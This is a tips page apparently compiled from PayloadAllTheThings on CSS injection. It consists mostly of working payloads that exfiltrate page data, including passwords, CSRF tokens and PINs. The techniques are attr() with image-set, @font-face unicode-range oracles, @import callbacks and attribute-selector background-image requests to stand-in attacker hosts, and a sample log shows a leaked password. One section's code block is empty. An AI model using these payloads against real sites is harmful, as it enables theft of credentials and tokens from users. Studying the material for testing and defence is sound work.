# CSS Injection — Tips

7 tips, payloads and methodology notes.

## CSS Injection

> CSS Injection is a vulnerability that occurs when an application allows untrusted CSS to be injected into a web page. This can be exploited to exfiltrate sensitive data, such as CSRF tokens or other secrets, by manipulating the page layout or triggering network requests based on element attributes.

> Source: PayloadAllTheThings

---

## Attribute Extraction via attr()

The CSS `attr()` function allows CSS to retrieve the value of an attribute of the selected element. With recent updates (see [Advanced attr()](https://developer.chrome.com/blog/advanced-attr)), this function can be used to extract input's value. Target HTML:

```html
<html> <head> <link rel="stylesheet" href="http://attacker.local/index.css"> </head> <body> <input type="text" name="password" value="supersecret"> </body> </html>
```

`index.css` (hosted by attacker):

```css
input[name="password"] { background: image-set(attr(value)) }
```

When `image-set()` is used with `attr()`, the browser may attempt to interpret the attribute value as a URL. If the stylesheet is cross-domain, the relative URL is resolved against the stylesheet's origin, not the page's origin. Resulting request on attacker's server:

```ps1
10.10.10.10 - - [15/Feb/2026 16:33:21] "GET /supersecret HTTP/1.1" 404 -
```

> Source: PayloadAllTheThings

---

## Inline Style Exfiltration

This advanced technique leverages CSS conditionals (like `if()`) and variables to perform logic directly within a style attribute. Example: Stealing a `data-uid` attribute if it matches a value between 1 and 10.

```html

```

> Source: PayloadAllTheThings

---

## CSS Font-face at-rule

> The @font-face CSS at-rule specifies a custom font with which to display text; the font can be loaded from either a remote server or a locally-installed font on the user's own computer. - Mozilla The `unicode-range` property allows specific fonts to be used for specific characters. We can abuse this to detect if a specific character is present on the page. If the character "A" is present, the browser attempts to load the font from `/?A`. If "C" is not present, that request is never made.

```html
<style> @font-face{ font-family:poc; src: url(http://attacker.example.com/?A); /* fetched */ unicode-range:U+0041; } @font-face{ font-family:poc; src: url(http://attacker.example.com/?B); /* fetched too */ unicode-range:U+0042; } @font-face{ font-family:poc; src: url(http://attacker.example.com/?C); /* not fetched */ unicode-range:U+0043; } #sensitive-information{ font-family:poc; } </style> AB
```

**Limitations:** * It cannot distinguish repeated characters (e.g., "AA" triggers the request once). * It does not determine the order of characters. * Despite these limitations, it is a very reliable oracle for checking character existence. * Chrome checked this as "WontFix": …

> Source: PayloadAllTheThings

---

## CSS Import at-rule

This technique is known as **Blind CSS Exfiltration**. It relies on importing external stylesheets to trigger callbacks.

```html
<style>@import url(http://[ATTACKER.DOMAIN.TLD]/staging?len=32);</style> <style>@import'//[ATTACKER.DOMAIN.TLD]'</style>
```

Frames do not always need to be reloaded to reevaluate CSS. The `@import` rule allows for latency; the browser will process the import and apply the new styles.

> Source: PayloadAllTheThings

---

## CSS Selectors

CSS selectors can be used to exfiltrate data. This technique is particularly useful because CSS is often allowed in CSP rules, whereas JavaScript is frequently blocked. The attack works by brute-forcing a token character by character. Once the first character is identified, the payload is updated to guess the second character, and so on. This often requires an iframe to reload the page with the new payload. * `input[value^=a]` (prefix attribute selector): Selects elements where the value starts with "a". * `input[value$=a]` (suffix attribute selector): Selects elements where the value ends with "a". * `input[value*=a]` (substring attribute selector): Selects elements where the value contains "a".

> Source: PayloadAllTheThings

---

## Exfiltration via Background Image

When a selector matches, the browser attempts to load the background image from a URL controlled by the attacker, thereby leaking the character.

```css
input[value^="TOKEN_012"] { background-image: url(http://attacker.example.com/?prefix=TOKEN_012); }
```

```css
input[name="pin"][value="1234"] { background: url(https://[ATTACKER.DOMAIN.TLD]/log?pin=1234); }
```

**Tips:** * **Hidden Inputs**: You cannot apply a background image directly to a hidden input field. Instead, use a sibling selector (`+` or `~`) to style a visible element that appears after the hidden input.

```css
input[name="csrf-token"][value^="a"] + input { background: url(https://[ATTACKER.DOMAIN.TLD]/?q=a) }
```

* **Has Selector**: The `:has()` pseudo-class allows styling a parent element based on its children.

```css
div:has(input[value="1337"]) { background:url(/collectData?value=1337); }
```

* **Concurrency**: Use both prefix and suffix selectors to speed up the guessing process. You can assign the prefix check to one property (e.g., `background`) and the suffix check to another (e.g., `list-style-image` or `border-image`).

> Source: PayloadAllTheThings
